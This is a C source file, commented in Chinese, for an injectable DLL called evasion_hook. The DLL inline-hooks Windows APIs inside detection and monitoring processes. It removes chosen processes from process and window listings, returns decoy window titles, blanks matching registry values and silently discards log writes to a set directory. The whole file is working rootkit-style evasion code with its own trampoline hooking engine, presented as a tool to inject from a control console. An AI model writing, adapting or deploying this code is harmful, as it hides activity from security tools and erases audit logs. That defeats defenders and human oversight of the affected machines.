// evasion_hook.c —— 注入到检测/采集进程，屏蔽它对我们进程与窗口的可见性
// 编译(MinGW): gcc -shared -O2 -static -o evasion_hook.dll evasion_hook.c -ladvapi32 -luser32 -lkernel32
// 注入: 在本控制台「API 与注入」页点击注入（自动释放内嵌 DLL 并生成 evasion_hook.ini）
//
// 拦截点：
//   NtQuerySystemInformation(SystemProcessInformation) → 过滤目标 PID
//   EnumWindows / EnumDesktopWindows                    → 过滤目标窗口
//   GetWindowTextW / GetForegroundWindow                → 返回诱饵 / 假装无前台
//   Process32FirstW / Process32NextW                    → 过滤目标 PID
//   RegQueryValueExW                                    → 过滤含目标 PID 串的值
//   WriteFile                                           → 吞掉写入 logdir 目录的日志
//
// 挂钩实现（安全版 inline hook + 跳板）：
//   1. 先解析 E9 / FF25 导入跳板，直接 hook 最终函数体（如 KernelBase!WriteFile）；
//   2. 用 x64 指令长度解码器按整条指令边界取 >=12 字节，绝不从半条指令切开；
//   3. 复制到目标附近（±1.75GB 内）分配的 trampoline，并对 RIP 相对 disp32 重定位；
//   4. trampoline 末尾 mov rax, base+N; jmp rax 跳回原函数剩余部分；
//      hook 内调用 oFunc(...) 走的是 trampoline，绝不会跳回 hook 造成无限递归；
//   5. 线程局部防重入 + Interlocked 防重复安装 + 配置每 5 秒自动热重载。

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

#define MAX_PIDS 64
#define HOOK_JMP_SIZE 14   // jmp qword ptr [rip+0] (6B) + imm64 (8B) = 14B（不改寄存器/栈/标志位）

static HMODULE g_hMod = NULL;
static DWORD g_pids[MAX_PIDS];
static volatile LONG g_pidCount = 0;
static wchar_t g_logDir[MAX_PATH] = {0};
static volatile LONG g_installed = 0;
static volatile ULONGLONG g_lastCfgLoad = 0;
static __thread int g_in_hook = 0;

// SystemProcessInformation 固定类值 = 5，用自带结构避免不同头文件 winternl 定义差异
#define AC_SYSTEM_PROCESS_INFORMATION 5
typedef struct _AC_SYS_PROC_INFO {
    ULONG NextEntryOffset;
    ULONG NumberOfThreads;
    LARGE_INTEGER WorkingSetPrivateSize;
    ULONG HardFaultCount;
    ULONG NumberOfThreadsHighWatermark;
    ULONGLONG CycleTime;
    LARGE_INTEGER CreateTime;
    LARGE_INTEGER UserTime;
    LARGE_INTEGER KernelTime;
    UNICODE_STRING ImageName;
    LONG BasePriority;
    HANDLE UniqueProcessId;
} AC_SYS_PROC_INFO, *PAC_SYS_PROC_INFO;

// ---- 原始函数指针（全部指向 trampoline）----
typedef NTSTATUS (WINAPI *PFN_NtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);
typedef BOOL (WINAPI *PFN_EnumWindows)(WNDENUMPROC, LPARAM);
typedef BOOL (WINAPI *PFN_EnumDesktopWindows)(HDESK, WNDENUMPROC, LPARAM);
typedef int  (WINAPI *PFN_GetWindowTextW)(HWND, LPWSTR, int);
typedef HWND (WINAPI *PFN_GetForegroundWindow)(void);
typedef BOOL (WINAPI *PFN_Process32FirstW)(HANDLE, LPPROCESSENTRY32W);
typedef BOOL (WINAPI *PFN_Process32NextW)(HANDLE, LPPROCESSENTRY32W);
typedef LONG (WINAPI *PFN_RegQueryValueExW)(HKEY, LPCWSTR, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
typedef BOOL (WINAPI *PFN_WriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);

static PFN_NtQuerySystemInformation oNtQuerySystemInformation = NULL;
static PFN_EnumWindows           oEnumWindows = NULL;
static PFN_EnumDesktopWindows    oEnumDesktopWindows = NULL;
static PFN_GetWindowTextW        oGetWindowTextW = NULL;
static PFN_GetForegroundWindow   oGetForegroundWindow = NULL;
static PFN_Process32FirstW       oProcess32FirstW = NULL;
static PFN_Process32NextW        oProcess32NextW = NULL;
static PFN_RegQueryValueExW      oRegQueryValueExW = NULL;
static PFN_WriteFile             oWriteFile = NULL;

static bool IsTargetPid(DWORD pid) {
    LONG n = g_pidCount;
    for (LONG i = 0; i < n && i < MAX_PIDS; i++)
        if (g_pids[i] == pid) return true;
    return false;
}

static bool IsTargetWindow(HWND hwnd) {
    if (!hwnd) return false;
    DWORD pid = 0;
    GetWindowThreadProcessId(hwnd, &pid);
    return IsTargetPid(pid);
}

static void LoadCfg(void) {
    if (!g_hMod) return;
    wchar_t ini[MAX_PATH] = {0};
    DWORD len = GetModuleFileNameW(g_hMod, ini, MAX_PATH);
    if (!len || len >= MAX_PATH) return;
    wchar_t *slash = wcsrchr(ini, L'\\');
    if (!slash) return;
    slash[1] = 0;
    wcscat_s(ini, MAX_PATH, L"evasion_hook.ini");

    wchar_t buf[1024] = {0};
    GetPrivateProfileStringW(L"cfg", L"pids", L"", buf, 1024, ini);
    DWORD tmp[MAX_PIDS];
    LONG n = 0;
    wchar_t *ctx = NULL;
    for (wchar_t *tok = wcstok_s(buf, L",", &ctx); tok && n < MAX_PIDS;
         tok = wcstok_s(NULL, L",", &ctx)) {
        while (*tok == L' ' || *tok == L'\t') tok++;
        int v = _wtoi(tok);
        if (v > 0) tmp[n++] = (DWORD)v;
    }
    wchar_t ld[MAX_PATH] = {0};
    GetPrivateProfileStringW(L"cfg", L"logdir", L"", ld, MAX_PATH, ini);

    // 先写数组内容再更新计数，避免读到半更新状态
    for (LONG i = 0; i < n; i++) g_pids[i] = tmp[i];
    g_pidCount = n;
    if (ld[0]) {
        wcscpy_s(g_logDir, MAX_PATH, ld);
        // 去掉末尾多余反斜杠，便于前缀匹配
        size_t dl = wcslen(g_logDir);
        while (dl > 3 && g_logDir[dl - 1] == L'\\') g_logDir[--dl] = 0;
    } else {
        g_logDir[0] = 0;
    }
}

static void MaybeReloadCfg(void) {
    ULONGLONG now = GetTickCount64();
    ULONGLONG last = g_lastCfgLoad;
    if (now - last >= 5000ULL) {
        g_lastCfgLoad = now;
        LoadCfg();
    }
}

// ---- EnumWindows 过滤 ----
typedef struct { WNDENUMPROC orig; LPARAM lp; } ENUMCTX;

static BOOL CALLBACK EnumFilterProc(HWND hwnd, LPARAM lp) {
    ENUMCTX *ctx = (ENUMCTX *)lp;
    if (!ctx || !ctx->orig) return FALSE;
    if (IsTargetWindow(hwnd)) return TRUE;
    return ctx->orig(hwnd, ctx->lp);
}

static BOOL WINAPI hkEnumWindows(WNDENUMPROC proc, LPARAM lp) {
    if (g_in_hook) return oEnumWindows(proc, lp);
    g_in_hook = 1;
    MaybeReloadCfg();
    ENUMCTX ctx = { proc, lp };
    BOOL r = oEnumWindows(EnumFilterProc, (LPARAM)&ctx);
    g_in_hook = 0;
    return r;
}

static BOOL WINAPI hkEnumDesktopWindows(HDESK desk, WNDENUMPROC proc, LPARAM lp) {
    if (g_in_hook) return oEnumDesktopWindows(desk, proc, lp);
    g_in_hook = 1;
    MaybeReloadCfg();
    ENUMCTX ctx = { proc, lp };
    BOOL r = oEnumDesktopWindows(desk, EnumFilterProc, (LPARAM)&ctx);
    g_in_hook = 0;
    return r;
}

static int WINAPI hkGetWindowTextW(HWND hwnd, LPWSTR buf, int maxc) {
    if (g_in_hook) return oGetWindowTextW(hwnd, buf, maxc);
    g_in_hook = 1;
    MaybeReloadCfg();
    int r;
    if (IsTargetWindow(hwnd)) {
        if (buf && maxc > 1) { wcscpy_s(buf, (size_t)maxc, L"系统空闲进程"); r = 6; }
        else r = 0;
    } else {
        r = oGetWindowTextW(hwnd, buf, maxc);
    }
    g_in_hook = 0;
    return r;
}

static HWND WINAPI hkGetForegroundWindow(void) {
    if (g_in_hook) return oGetForegroundWindow();
    g_in_hook = 1;
    HWND h = oGetForegroundWindow();
    HWND r = (h && IsTargetWindow(h)) ? NULL : h;
    g_in_hook = 0;
    return r;
}

static BOOL WINAPI hkProcess32FirstW(HANDLE snap, LPPROCESSENTRY32W pe) {
    if (g_in_hook) return oProcess32FirstW(snap, pe);
    g_in_hook = 1;
    MaybeReloadCfg();
    BOOL r = FALSE;
    while (oProcess32FirstW(snap, pe)) {
        if (!IsTargetPid(pe->th32ProcessID)) { r = TRUE; break; }
    }
    g_in_hook = 0;
    return r;
}

static BOOL WINAPI hkProcess32NextW(HANDLE snap, LPPROCESSENTRY32W pe) {
    if (g_in_hook) return oProcess32NextW(snap, pe);
    g_in_hook = 1;
    while (oProcess32NextW(snap, pe)) {
        if (!IsTargetPid(pe->th32ProcessID)) { g_in_hook = 0; return TRUE; }
    }
    g_in_hook = 0;
    return FALSE;
}

static LONG WINAPI hkRegQueryValueExW(HKEY hk, LPCWSTR name, LPDWORD res, LPDWORD type,
                                      LPBYTE data, LPDWORD cb) {
    LONG r = oRegQueryValueExW(hk, name, res, type, data, cb);
    if (g_in_hook) return r;
    g_in_hook = 1;
    if (r == ERROR_SUCCESS && data && type && *type == REG_SZ && g_pidCount > 0) {
        wchar_t *s = (wchar_t *)data;
        for (int i = 0; i < g_pidCount; i++) {
            wchar_t num[16];
            wsprintfW(num, L"%lu", g_pids[i]);
            if (wcsstr(s, num)) {
                if (cb) *cb = sizeof(wchar_t);
                s[0] = 0;
                break;
            }
        }
    }
    g_in_hook = 0;
    return r;
}

static NTSTATUS WINAPI hkNtQuerySystemInformation(ULONG cls, PVOID buf, ULONG len, PULONG retLen) {
    NTSTATUS st = oNtQuerySystemInformation(cls, buf, len, retLen);
    if (g_in_hook) return st;
    g_in_hook = 1;
    MaybeReloadCfg();
    if (st != 0 || cls != AC_SYSTEM_PROCESS_INFORMATION || !buf || !g_pidCount) {
        g_in_hook = 0;
        return st;
    }

    PAC_SYS_PROC_INFO cur = (PAC_SYS_PROC_INFO)buf;
    PAC_SYS_PROC_INFO prev = NULL;
    int headMoved = 0;
    int guard = 0;
    while (cur && guard++ < 8192) {
        if (IsTargetPid((DWORD)(ULONG_PTR)cur->UniqueProcessId)) {
            ULONG nextOff = cur->NextEntryOffset;
            if (nextOff == 0) {
                if (prev) prev->NextEntryOffset = 0;
                break;
            }
            if (!prev) {
                PUCHAR next = (PUCHAR)cur + nextOff;
                ULONG total = 0;
                PAC_SYS_PROC_INFO walk = (PAC_SYS_PROC_INFO)next;
                int wguard = 0;
                while (walk && wguard++ < 8192) {
                    if (walk->NextEntryOffset == 0) {
                        total += (ULONG)sizeof(AC_SYS_PROC_INFO);
                        break;
                    }
                    total += walk->NextEntryOffset;
                    walk = (PAC_SYS_PROC_INFO)((PUCHAR)walk + walk->NextEntryOffset);
                }
                if (total > 0) memmove(cur, next, total);
                if (headMoved) break;
                headMoved = 1;
                continue;
            }
            prev->NextEntryOffset += nextOff;
            cur = (PAC_SYS_PROC_INFO)((PUCHAR)cur + nextOff);
            continue;
        }
        prev = cur;
        if (cur->NextEntryOffset == 0) break;
        cur = (PAC_SYS_PROC_INFO)((PUCHAR)cur + cur->NextEntryOffset);
    }
    g_in_hook = 0;
    return st;
}

static BOOL WINAPI hkWriteFile(HANDLE hFile, LPCVOID buf, DWORD n,
                               LPDWORD written, LPOVERLAPPED ov) {
    if (!g_in_hook && g_logDir[0] && buf && n) {
        g_in_hook = 1;
        MaybeReloadCfg();
        BOOL swallowed = FALSE;
        if (g_logDir[0]) {
            wchar_t path[MAX_PATH] = {0};
            DWORD len = GetFinalPathNameByHandleW(hFile, path, MAX_PATH, FILE_NAME_NORMALIZED);
            if (len > 0 && len < MAX_PATH) {
                const wchar_t *p = path;
                if (wcsncmp(p, L"\\\\?\\", 4) == 0) p += 4;
                size_t dlen = wcslen(g_logDir);
                if (dlen > 0 && _wcsnicmp(p, g_logDir, dlen) == 0 &&
                    (p[dlen] == L'\\' || p[dlen] == L'\0')) {
                    if (written) *written = n;
                    swallowed = TRUE;
                }
            }
        }
        g_in_hook = 0;
        if (swallowed) return TRUE;
    }
    return oWriteFile(hFile, buf, n, written, ov);
}

// ================= x64 指令长度解码器（表驱动） =================
#define C_MODRM   0x01
#define C_IMM8    0x02
#define C_IMM32   0x04   // imm16(若66前缀) 或 imm32（REX.W 时仍为 imm32 符号扩展）
#define C_BR32    0x08   // E8/E9：rel32 分支
#define C_BR8     0x10   // EB/Jcc短/LOOP：rel8 分支
#define C_MOV64   0x20   // B8..BF：REX.W 时 imm64，否则 imm32（66 时 imm16）
#define C_GRP3    0x40   // F6/F7：仅 reg 为 0/1（TEST）时带立即数

static unsigned char g_c1[256];
static unsigned char g_c2[256];
static int g_tables_ready = 0;

static void InitTables(void) {
    if (g_tables_ready) return;
    for (int i = 0; i < 256; i++) { g_c1[i] = 0; g_c2[i] = 0; }

    // AL/eAX 累加器立即数：04/05, 0C/0D, ..., 3C/3D
    for (int base = 0x00; base <= 0x38; base += 8) {
        g_c1[base + 0] = C_MODRM;
        g_c1[base + 1] = C_MODRM;
        g_c1[base + 2] = C_MODRM;
        g_c1[base + 3] = C_MODRM;
        g_c1[base + 4] = C_IMM8;
        g_c1[base + 5] = C_IMM32;
    }
    g_c1[0x62] = C_MODRM;
    g_c1[0x63] = C_MODRM;
    g_c1[0x68] = C_IMM32;
    g_c1[0x69] = C_MODRM | C_IMM32;
    g_c1[0x6A] = C_IMM8;
    g_c1[0x6B] = C_MODRM | C_IMM8;
    for (int i = 0x70; i <= 0x7F; i++) g_c1[i] = C_IMM8 | C_BR8;
    g_c1[0x80] = C_MODRM | C_IMM8;
    g_c1[0x81] = C_MODRM | C_IMM32;
    g_c1[0x82] = C_MODRM | C_IMM8;
    g_c1[0x83] = C_MODRM | C_IMM8;
    for (int i = 0x84; i <= 0x8F; i++) g_c1[i] = C_MODRM;
    g_c1[0xA8] = C_IMM8;
    g_c1[0xA9] = C_IMM32;
    for (int i = 0xB0; i <= 0xB7; i++) g_c1[i] = C_IMM8;
    for (int i = 0xB8; i <= 0xBF; i++) g_c1[i] = C_MOV64;
    g_c1[0xC0] = C_MODRM | C_IMM8;
    g_c1[0xC1] = C_MODRM | C_IMM8;
    g_c1[0xC6] = C_MODRM | C_IMM8;
    g_c1[0xC7] = C_MODRM | C_IMM32;
    for (int i = 0xD0; i <= 0xD3; i++) g_c1[i] = C_MODRM;
    g_c1[0xE8] = C_BR32 | C_IMM32;
    g_c1[0xE9] = C_BR32 | C_IMM32;
    g_c1[0xEB] = C_BR8 | C_IMM8;
    for (int i = 0xE0; i <= 0xE3; i++) g_c1[i] = C_BR8 | C_IMM8;
    g_c1[0xF6] = C_MODRM | C_GRP3;
    g_c1[0xF7] = C_MODRM | C_GRP3;
    for (int i = 0xFE; i <= 0xFF; i++) g_c1[i] = C_MODRM;

    // 0F 二位操作码
    for (int i = 0x80; i <= 0x8F; i++) g_c2[i] = C_IMM32 | C_BR32;
    g_c2[0x05] = g_c2[0x07] = g_c2[0x0B] = 0;
    for (int i = 0x30; i <= 0x37; i++) g_c2[i] = 0;
    g_c2[0x77] = 0;
    g_c2[0xA0] = g_c2[0xA1] = g_c2[0xA2] = 0;
    g_c2[0xA8] = g_c2[0xA9] = g_c2[0xAA] = 0;
    for (int i = 0xC8; i <= 0xCF; i++) g_c2[i] = 0;
    // 其余默认全部带 ModRM，先全置 C_MODRM 再覆盖上面的无 ModRM 项
    unsigned char defaults[256];
    for (int i = 0; i < 256; i++) defaults[i] = C_MODRM;
    defaults[0x05] = defaults[0x07] = defaults[0x0B] = 0;
    for (int i = 0x30; i <= 0x37; i++) defaults[i] = 0;
    defaults[0x77] = 0;
    defaults[0xA0] = defaults[0xA1] = defaults[0xA2] = 0;
    defaults[0xA8] = defaults[0xA9] = defaults[0xAA] = 0;
    for (int i = 0xC8; i <= 0xCF; i++) defaults[i] = 0;
    for (int i = 0x80; i <= 0x8F; i++) defaults[i] = C_IMM32 | C_BR32;
    for (int i = 0x70; i <= 0x73; i++) defaults[i] = C_MODRM | C_IMM8;
    defaults[0xA4] = defaults[0xAC] = defaults[0xBA] = C_MODRM | C_IMM8;
    defaults[0xC2] = defaults[0xC4] = defaults[0xC5] = defaults[0xC6] = C_MODRM | C_IMM8;
    // 0x38 / 0x3A 是三字节前缀，单独标记 0xFF 由解码函数处理
    defaults[0x38] = defaults[0x3A] = 0xFF;
    memcpy(g_c2, defaults, 256);
    g_tables_ready = 1;
}

typedef struct {
    int len;
    int rip_rel;
    int disp_off;
    int branch_rel;
} InsnInfo;

static int parse_modrm(const unsigned char *p, int i, int *reg_out,
                       int *rip_rel, int *disp_off) {
    unsigned char m = p[i];
    int mod = m >> 6;
    int reg = (m >> 3) & 7;
    int rm = m & 7;
    i++;
    if (mod != 3) {
        if (rm == 4) {
            unsigned char sib = p[i++];
            if (mod == 0 && (sib & 7) == 5) i += 4;  // SIB base=5 为绝对 disp32，不是 RIP 相对
        } else if (mod == 0 && rm == 5) {
            *rip_rel = 1;
            *disp_off = i;
            i += 4;
        }
        if (mod == 1) i += 1;
        else if (mod == 2) i += 4;
    }
    *reg_out = reg;
    return i;
}

static InsnInfo decode_insn(const unsigned char *p) {
    InsnInfo r = {0, 0, 0, 0};
    InitTables();
    int i = 0;
    int p66 = 0, rex_w = 0, vex_map = 0;
    for (;;) {
        unsigned char b = p[i];
        if (b == 0x66) { p66 = 1; i++; }
        else if (b == 0xF0 || b == 0xF2 || b == 0xF3 || b == 0x2E || b == 0x36 ||
                 b == 0x3E || b == 0x26 || b == 0x64 || b == 0x65 || b == 0x67) {
            i++;
        } else if (b >= 0x40 && b <= 0x4F) {
            if (b & 8) rex_w = 1;
            i++;
        } else break;
        if (i > 14) return r;
    }

    unsigned char op = p[i++];
    unsigned cls = 0;
    int special_tail = 0;  // 0=普通, 1=C2, 2=C8, 3=CD

    if (op == 0xC5) {            // 2 字节 VEX
        i++;
        op = p[i++];
        vex_map = 1;
    } else if (op == 0xC4) {     // 3 字节 VEX
        vex_map = p[i] & 0x1F;
        i += 2;
        op = p[i++];
    }

    if (vex_map) {
        cls = C_MODRM;
        if (vex_map == 3 || op == 0x70 || op == 0x71 || op == 0x72 || op == 0x73 ||
            op == 0xC2 || op == 0xC4 || op == 0xC5 || op == 0xC6 || op == 0xA4 || op == 0xAC) {
            cls |= C_IMM8;
        }
    } else if (op == 0x0F) {
        unsigned char op2 = p[i++];
        cls = g_c2[op2];
        if (cls == 0xFF) {
            i++;  // op3
            cls = (op2 == 0x3A) ? (C_MODRM | C_IMM8) : C_MODRM;
        }
    } else {
        cls = g_c1[op];
        if (op == 0xC2) special_tail = 1;
        else if (op == 0xC8) special_tail = 2;
        else if (op == 0xCD) special_tail = 3;
    }

    int reg = 0, rip_rel = 0, disp_off = 0;
    if (cls & C_MODRM) {
        i = parse_modrm(p, i, &reg, &rip_rel, &disp_off);
        if (rip_rel) {
            r.rip_rel = 1;
            r.disp_off = disp_off;
        }
    }

    int imm_bytes = 0;
    if (special_tail == 1) imm_bytes = 2;
    else if (special_tail == 2) imm_bytes = 3;
    else if (special_tail == 3) imm_bytes = 1;
    else {
        if (cls & C_GRP3) {
            if (reg == 0 || reg == 1) imm_bytes += (op == 0xF6) ? 1 : (p66 ? 2 : 4);
        } else {
            if (cls & C_IMM8) imm_bytes += 1;
            if (cls & C_IMM32) imm_bytes += p66 ? 2 : 4;
        }
        if (cls & C_MOV64) {
            if (p66) imm_bytes += 2;
            else if (rex_w) imm_bytes += 8;
            else imm_bytes += 4;
        }
    }

    if (cls & (C_BR32 | C_BR8)) r.branch_rel = 1;
    r.len = i + imm_bytes;
    if (r.len <= 0 || r.len > 15) {
        r.len = 0;
        return r;
    }
    return r;
}

// ================= Inline Hook + Trampoline 安装 =================

static void EmitJump64(unsigned char *dst, const void *target) {
    dst[0] = 0xFF; dst[1] = 0x25;
    dst[2] = 0; dst[3] = 0; dst[4] = 0; dst[5] = 0;
    *(const void **)(dst + 6) = target;
}

static void *ResolveThunk(void *fn) {
    unsigned char *p = (unsigned char *)fn;
    for (int hop = 0; hop < 8; hop++) {
        if (p[0] == 0xE9) {
            LONG rel = *(LONG *)(p + 1);
            p = p + 5 + rel;
        } else if (p[0] == 0xFF && p[1] == 0x25) {
            LONG disp = *(LONG *)(p + 2);
            p = *(unsigned char **)(p + 6 + disp);
        } else if (p[0] == 0x48 && p[1] == 0xFF && p[2] == 0x25) {
            LONG disp = *(LONG *)(p + 3);
            p = *(unsigned char **)(p + 7 + disp);
        } else {
            break;
        }
        if (!p) return fn;
    }
    return p;
}

static void *AllocNear(const void *target, SIZE_T size) {
    const ULONG_PTR delta_max = 0x78000000ULL;  // < ±2GB（disp32 安全范围 2GB 留余量）
    ULONG_PTR target_addr = (ULONG_PTR)target;
    ULONG_PTR lo_limit = target_addr > delta_max ? target_addr - delta_max : 0x10000ULL;
    ULONG_PTR hi_limit = target_addr + delta_max;
    if (hi_limit < target_addr) hi_limit = ~0ULL - 0x10000ULL;

    MEMORY_BASIC_INFORMATION mbi;
    // 方向 0：从 target 向上查；方向 1：从 target 向下查。整块跳过非空闲区域
    for (int dir = 0; dir < 2; dir++) {
        ULONG_PTR cur = dir == 0
            ? ((target_addr + 0xFFFFULL) & ~(ULONG_PTR)0xFFFFULL)
            : (target_addr & ~(ULONG_PTR)0xFFFFULL);
        for (int guard = 0; guard < 65536; guard++) {
            if (dir == 0 && cur >= hi_limit) break;
            if (dir == 1 && cur <= lo_limit) break;
            if (cur < 0x10000ULL) break;
            if (!VirtualQuery((LPCVOID)cur, &mbi, sizeof(mbi))) break;

            if (mbi.State == MEM_FREE) {
                ULONG_PTR rstart = ((ULONG_PTR)mbi.BaseAddress + 0xFFFFULL) & ~(ULONG_PTR)0xFFFFULL;
                ULONG_PTR rend = (ULONG_PTR)mbi.BaseAddress + mbi.RegionSize;
                if (rstart < cur) rstart = cur;
                if (rstart + size <= rend) {
                    LPVOID p = VirtualAlloc((LPVOID)rstart, size, MEM_RESERVE | MEM_COMMIT,
                                            PAGE_EXECUTE_READWRITE);
                    if (p) {
                        LONG_PTR d = (LONG_PTR)((ULONG_PTR)p - (LONG_PTR)target_addr);
                        if (d >= -0x7FFF0000LL && d <= 0x7FFF0000LL) return p;
                        VirtualFree(p, 0, MEM_RELEASE);
                    }
                }
                cur = (rend + 0xFFFFULL) & ~(ULONG_PTR)0xFFFFULL;
            } else {
                if (dir == 0) {
                    cur = (((ULONG_PTR)mbi.BaseAddress + mbi.RegionSize) + 0xFFFFULL) & ~(ULONG_PTR)0xFFFFULL;
                } else {
                    ULONG_PTR rb = (ULONG_PTR)mbi.BaseAddress;
                    cur = rb > 0x10000ULL ? (rb - 0x10000ULL) : 0;
                }
            }
        }
    }
    return NULL;
}

// 先准备 trampoline 与描述符，再在挂起其它线程的极短窗口内原子提交补丁
typedef struct {
    unsigned char *base;
    unsigned char *tramp;
    int n;
    void *hook_fn;
    void **orig_slot;
} HookItem;

static int PrepareHook(HookItem *it, const char *dll, const char *func, void *hook_fn, void **orig_slot) {
    HMODULE mod = GetModuleHandleA(dll);
    if (!mod) mod = LoadLibraryA(dll);
    if (!mod) return 0;
    void *exported = (void *)GetProcAddress(mod, func);
    if (!exported) return 0;
    unsigned char *base = (unsigned char *)ResolveThunk(exported);
    if (!base) return 0;

    int n = 0;
    for (int cnt = 0; cnt < 16 && n < HOOK_JMP_SIZE; cnt++) {
        InsnInfo ii = decode_insn(base + n);
        if (ii.len <= 0 || ii.branch_rel) return 0;
        n += ii.len;
    }
    if (n < HOOK_JMP_SIZE || n > 64) return 0;

    unsigned char *tramp = (unsigned char *)AllocNear(base, n + 16);
    if (!tramp) return 0;

    int off = 0;
    while (off < n) {
        InsnInfo ii = decode_insn(base + off);
        if (ii.len <= 0) { VirtualFree(tramp, 0, MEM_RELEASE); return 0; }
        memcpy(tramp + off, base + off, ii.len);
        if (ii.rip_rel) {
            LONG old_disp = *(LONG *)(base + off + ii.disp_off);
            LONG_PTR abs_target = (LONG_PTR)(base + off + ii.len) + (LONG_PTR)old_disp;
            LONG_PTR new_disp = abs_target - (LONG_PTR)(tramp + off + ii.len);
            if (new_disp < -2147483648LL || new_disp > 2147483647LL) {
                VirtualFree(tramp, 0, MEM_RELEASE);
                return 0;
            }
            *(LONG *)(tramp + off + ii.disp_off) = (LONG)new_disp;
        }
        off += ii.len;
    }
    EmitJump64(tramp + n, base + n);
    FlushInstructionCache(GetCurrentProcess(), tramp, n + HOOK_JMP_SIZE);

    // 原函数跳板指针先写好（但此刻还没有任何线程会跳进 hook）
    *orig_slot = (void *)tramp;

    it->base = base;
    it->tramp = tramp;
    it->n = n;
    it->hook_fn = hook_fn;
    it->orig_slot = orig_slot;
    return 1;
}

static void CommitHookPatch(HookItem *it) {
    unsigned char *base = it->base;
    int n = it->n;
    DWORD old_prot = 0;
    if (!VirtualProtect(base, n, PAGE_EXECUTE_READWRITE, &old_prot)) return;
    // 一次性整段构造到局部缓冲再 memcpy，缩短非原子窗口
    unsigned char buf[64];
    EmitJump64(buf, it->hook_fn);
    for (int i = HOOK_JMP_SIZE; i < n; i++) buf[i] = 0x90;
    memcpy(base, buf, n);
    VirtualProtect(base, n, old_prot, &old_prot);
    FlushInstructionCache(GetCurrentProcess(), base, n);
}

typedef struct {
    DWORD *tids;
    int count;
} SuspendedThreads;

static void SuspendOthers(SuspendedThreads *st) {
    st->count = 0;
    st->tids = NULL;
    DWORD my_pid = GetCurrentProcessId();
    DWORD my_tid = GetCurrentThreadId();

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (!snap || snap == INVALID_HANDLE_VALUE) return;
    THREADENTRY32 te;
    te.dwSize = sizeof(te);
    DWORD cap = 256;
    st->tids = (DWORD *)HeapAlloc(GetProcessHeap(), 0, cap * sizeof(DWORD));
    if (!st->tids) { CloseHandle(snap); return; }

    if (Thread32First(snap, &te)) {
        do {
            if (te.th32OwnerProcessID != my_pid || te.th32ThreadID == my_tid) continue;
            if (st->count >= (int)cap) {
                cap *= 2;
                DWORD *nt = (DWORD *)HeapReAlloc(GetProcessHeap(), 0, st->tids, cap * sizeof(DWORD));
                if (!nt) break;
                st->tids = nt;
            }
            HANDLE h = OpenThread(THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);
            if (!h) continue;
            if (SuspendThread(h) != (DWORD)-1) {
                st->tids[st->count++] = te.th32ThreadID;
            }
            CloseHandle(h);
        } while (Thread32Next(snap, &te));
    }
    CloseHandle(snap);
}

static void ResumeOthers(SuspendedThreads *st) {
    if (!st || !st->tids) return;
    for (int i = 0; i < st->count; i++) {
        HANDLE h = OpenThread(THREAD_SUSPEND_RESUME, FALSE, st->tids[i]);
        if (h) { ResumeThread(h); CloseHandle(h); }
    }
    HeapFree(GetProcessHeap(), 0, st->tids);
    st->tids = NULL;
    st->count = 0;
}

static void InstallHooks(void) {
    if (InterlockedCompareExchange(&g_installed, 1, 0) != 0) return;

    LoadLibraryA("user32.dll");
    LoadLibraryA("advapi32.dll");
    LoadLibraryA("kernel32.dll");
    LoadLibraryA("ntdll.dll");

    g_lastCfgLoad = GetTickCount64();
    LoadCfg();

    HookItem items[16];
    int nitems = 0;
    #define ADD_HOOK(slot, dll, fn, hk) do { \
        HookItem tmp; \
        if (PrepareHook(&tmp, dll, fn, (void *)(hk), (void **)&(slot))) items[nitems++] = tmp; \
    } while (0)

    ADD_HOOK(oNtQuerySystemInformation, "ntdll.dll", "NtQuerySystemInformation", hkNtQuerySystemInformation);
    ADD_HOOK(oEnumWindows, "user32.dll", "EnumWindows", hkEnumWindows);
    ADD_HOOK(oEnumDesktopWindows, "user32.dll", "EnumDesktopWindows", hkEnumDesktopWindows);
    ADD_HOOK(oGetWindowTextW, "user32.dll", "GetWindowTextW", hkGetWindowTextW);
    ADD_HOOK(oGetForegroundWindow, "user32.dll", "GetForegroundWindow", hkGetForegroundWindow);
    ADD_HOOK(oProcess32FirstW, "kernel32.dll", "Process32FirstW", hkProcess32FirstW);
    ADD_HOOK(oProcess32NextW, "kernel32.dll", "Process32NextW", hkProcess32NextW);
    ADD_HOOK(oRegQueryValueExW, "advapi32.dll", "RegQueryValueExW", hkRegQueryValueExW);
    ADD_HOOK(oWriteFile, "kernel32.dll", "WriteFile", hkWriteFile);

    if (nitems > 0) {
        SuspendedThreads st;
        SuspendOthers(&st);
        for (int i = 0; i < nitems; i++) CommitHookPatch(&items[i]);
        ResumeOthers(&st);
    }
}

static DWORD WINAPI InstallThread(LPVOID unused) {
    (void)unused;
    InstallHooks();
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hMod, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        g_hMod = hMod;
        DisableThreadLibraryCalls(hMod);
        HANDLE th = CreateThread(NULL, 0, InstallThread, NULL, 0, NULL);
        if (th) CloseHandle(th);
    }
    return TRUE;
}
